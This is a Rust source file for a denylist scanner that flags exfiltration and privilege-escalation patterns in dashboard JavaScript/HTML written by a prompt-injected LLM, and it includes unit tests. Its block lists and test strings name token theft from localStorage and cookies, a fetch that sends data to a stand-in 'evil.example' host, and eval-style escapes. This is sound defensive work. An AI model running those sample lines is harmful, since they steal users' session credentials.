//! Tripwire for JavaScript/HTML that the LLM writes into dashboards and widget types.
//!
//! This is NOT a sandbox. A determined author can evade any denylist. The real
//! boundaries are ThingsBoard permissions, a Content-Security-Policy on the
//! ThingsBoard frontend, and human review before a draft is shared (see README).
//! The tripwire catches the obvious exfiltration and privilege-escalation
//! patterns a prompt-injected LLM would produce, and fails closed.

use serde_json::Value;

/// Identifiers matched on word boundaries (case-insensitive).
const DENY_WORDS: &[&str] = &[
    // token / credential access
    "localstorage",
    "sessionstorage",
    "indexeddb",
    "cookie",
    "jwt",
    "jwt_token",
    "refresh_token",
    "$injector",
    "injector",
    // network access beyond ThingsBoard subscriptions
    "fetch",
    "xmlhttprequest",
    "sendbeacon",
    "websocket",
    "eventsource",
    "importscripts",
    "import",
    "http",
    // dynamic code
    "eval",
    "constructor",
    "atob",
    "fromcharcode",
    // cross-window
    "postmessage",
    "opener",
    "srcdoc",
];

/// Substrings matched anywhere (case-insensitive, whitespace removed).
const DENY_SUBSTRINGS: &[&str] = &[
    "newfunction",
    "javascript:",
    "window.top",
    "window.parent",
    "document.domain",
    "\\x",
    "\\u",
];

/// HTML tags, matched as `<tag` followed by a non-name character, so ThingsBoard's
/// own `<link-act>` tooltip tag is not mistaken for `<link>`.
const DENY_TAGS: &[&str] = &[
    "script", "iframe", "object", "embed", "form", "base", "meta", "link",
];

fn is_ident(c: char) -> bool {
    c.is_ascii_alphanumeric() || c == '_' || c == '$'
}

fn contains_word(hay: &str, word: &str) -> bool {
    let mut start = 0;
    while let Some(pos) = hay[start..].find(word) {
        let i = start + pos;
        let before = hay[..i].chars().next_back();
        let after = hay[i + word.len()..].chars().next();
        // `$injector`: the `$` is part of the word, so only check outside it.
        if !before.is_some_and(is_ident) && !after.is_some_and(is_ident) {
            return true;
        }
        start = i + word.len().max(1);
    }
    false
}

fn contains_tag(hay: &str, tag: &str) -> bool {
    let open = format!("<{tag}");
    hay.match_indices(&open).any(|(i, _)| {
        !hay[i + open.len()..]
            .chars()
            .next()
            .is_some_and(|c| is_ident(c) || c == '-')
    })
}

/// Returns `path: pattern` for every hit. Empty means nothing obvious was found.
pub fn scan(value: &Value) -> Vec<String> {
    let mut hits = Vec::new();
    walk(value, "$", &mut hits);
    hits
}

fn walk(value: &Value, path: &str, hits: &mut Vec<String>) {
    match value {
        Value::String(s) => check(s, path, hits),
        Value::Array(items) => {
            for (i, v) in items.iter().enumerate() {
                walk(v, &format!("{path}[{i}]"), hits);
            }
        }
        Value::Object(map) => {
            for (k, v) in map {
                let p = format!("{path}.{k}");
                // Keys can carry code too (e.g. computed CSS selectors), check them.
                check(k, &p, hits);
                walk(v, &p, hits);
            }
        }
        _ => {}
    }
}

fn check(s: &str, path: &str, hits: &mut Vec<String>) {
    let lower = s.to_lowercase();
    // Whitespace separates words, so word checks keep it; substring checks drop it
    // to catch `new  Function` and `fetch (`.
    let squashed: String = lower.chars().filter(|c| !c.is_whitespace()).collect();
    for w in DENY_WORDS {
        if contains_word(&lower, w) {
            hits.push(format!("{path}: '{w}'"));
        }
    }
    for tag in DENY_TAGS {
        if contains_tag(&lower, tag) {
            hits.push(format!("{path}: '<{tag}'"));
        }
    }
    for sub in DENY_SUBSTRINGS {
        if squashed.contains(sub) {
            hits.push(format!("{path}: '{sub}'"));
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn blocks_exfiltration_patterns() {
        for bad in [
            "var t = localStorage.getItem('jwt_token');",
            "fetch ('https://evil.example/?d=' + x)",
            "new  Function('return this')()",
            "[].constructor.constructor('x')()",
            "self.ctx.$injector.get('AuthService')",
            "<img src=x onerror=1><script>1</script>",
            "self.ctx.http.get('/api/apiKey')",
            "navigator.sendBeacon(u, d)",
            "'\\x6c' + 'ocal'",
            "document.cookie",
            "return localStorage.getItem('x')",
            "return\tfetch(u)",
        ] {
            assert!(
                !scan(&json!({ "a": { "b": [bad] } })).is_empty(),
                "missed: {bad}"
            );
        }
    }

    #[test]
    fn allows_ordinary_widget_code() {
        let ok = json!({
            "widgets": { "w1": { "config": {
                "settings": { "markdownTextFunction": "return '<b>' + data[0].temperature.toFixed(1) + ' °C</b>';" },
                "cardHtml": "<div class='card'>${temperature}</div>",
                "cardCss": ".card { color: #333; }",
                "interval": 1000,
                "retrievalMode": "evaluateLater",
                "url": "https://tile.openstreetmap.org/{z}/{x}/{y}.png"
            }}}
        });
        assert_eq!(scan(&ok), Vec::<String>::new());
    }

    #[test]
    fn reports_path() {
        let hits = scan(&json!({ "w": [ { "js": "eval(x)" } ] }));
        assert_eq!(hits, vec!["$.w[0].js: 'eval'"]);
    }
}
